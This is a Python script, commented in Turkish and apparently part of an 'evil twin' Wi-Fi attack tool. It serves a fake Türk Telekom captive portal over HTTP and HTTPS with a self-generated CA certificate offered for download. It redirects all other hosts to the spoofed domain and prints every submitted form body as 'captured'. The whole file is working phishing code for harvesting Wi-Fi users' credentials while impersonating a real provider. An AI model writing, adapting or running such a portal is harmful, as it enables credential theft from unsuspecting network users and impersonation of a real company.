# -*- coding: utf-8 -*-
"""Windows demo: HTTP (80) + HTTPS (443) portal sunucusu.
hosts dosyasinda wifi.turktelekom.com.tr -> 127.0.0.1 ise tarayicida
https://wifi.turktelekom.com.tr acilarak HTTPS portal gosterilir."""
import sys
sys.stdout.reconfigure(encoding="utf-8", errors="replace")
import http.server
import ssl
import threading
import evil_twin_tool as et
import portals

TEMPLATE = "turk_telekom"
DOMAIN = portals.get_portal_domain(TEMPLATE)
HTML = portals.get_portal_html(TEMPLATE)

certs = et.ensure_certs()
ssl_ctx = None
if certs:
    server_crt, server_key, ca_crt = certs
    ssl_ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ssl_ctx.load_cert_chain(server_crt, server_key)
    print(f"HTTPS aktif - CA: {ca_crt}", flush=True)
else:
    print("HTTPS yok, sadece HTTP", flush=True)


class PortalHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        host = (self.headers.get("Host") or "").split(":")[0]
        print(f"[ISTEK] {self.path} (Host={host})", flush=True)
        if self.path == "/ca.crt" and certs:
            with open(certs[2], "rb") as f:
                data = f.read()
            self.send_response(200)
            self.send_header("Content-type", "application/x-x509-ca-cert")
            self.end_headers()
            self.wfile.write(data)
            return
        if host != DOMAIN:
            scheme = "https" if ssl_ctx else "http"
            self.send_response(302)
            self.send_header("Location", f"{scheme}://{DOMAIN}/")
            self.end_headers()
            return
        self.send_response(200)
        self.send_header("Content-type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(HTML.encode())

    def do_POST(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode(errors="replace")
        print(f"[YAKALANDI] {body}", flush=True)
        self.send_response(200)
        self.end_headers()
        self.wfile.write("<h1>Bağlantınız onaylandı.</h1>".encode())

    def log_message(self, *a):
        pass


if ssl_ctx:
    s = http.server.HTTPServer(("0.0.0.0", 443), PortalHandler)
    s.socket = ssl_ctx.wrap_socket(s.socket, server_side=True)
    threading.Thread(target=s.serve_forever, daemon=True).start()
    print(f"HTTPS calisiyor: https://{DOMAIN}/", flush=True)

h = http.server.HTTPServer(("0.0.0.0", 80), PortalHandler)
print(f"HTTP calisiyor : http://{DOMAIN}/", flush=True)
h.serve_forever()
